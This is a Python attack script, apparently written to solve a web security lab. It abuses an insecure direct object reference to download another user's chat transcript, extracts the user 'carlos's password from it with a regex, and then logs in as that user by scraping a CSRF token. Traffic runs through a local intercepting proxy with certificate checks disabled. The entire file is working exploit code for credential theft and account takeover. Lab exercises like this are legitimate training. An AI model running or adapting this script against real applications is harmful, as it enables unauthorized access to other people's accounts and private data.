import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def retrive_password(s, url):
    chat_url = url + "/download-transcript/1.txt"
    r = s.get(chat_url, verify=False, proxies=proxies)
    res = r.text
    if 'password' in res:
        print("[+] Found Carlos's password...")
        carlos_password = re.findall(r'password is (.*)\.', res)
        return carlos_password[0]
    else:
        print("[-] Could not find Carlos's password.")
        sys.exit(-1)

def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies)
    soup = BeautifulSoup(r.text, 'html.parser')
    csrf = soup.find("input", {'name': 'csrf'})['value']
    return csrf

def login(s, url, password):
    login_url = url + "/login"
    csrf_token = get_csrf_token(s, login_url)
    data_login = {"username": "carlos", "password": password, "csrf": csrf_token}
    r = s.post(login_url, data=data_login, verify=False, proxies=proxies)
    res = r.text
    if "Log out" in res:
        print("[+] Successfully logged in as carlos")
    else:
        print("[-] Failed login")
        sys.exit(-1)

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"[+] Usage: python3 {sys.argv} https://vulnserver.com")
        sys.exit(-1)
    s = requests.Session()
    url = sys.argv[1].rstrip("/")
    password = retrive_password(s,url)
    login(s,url,password)
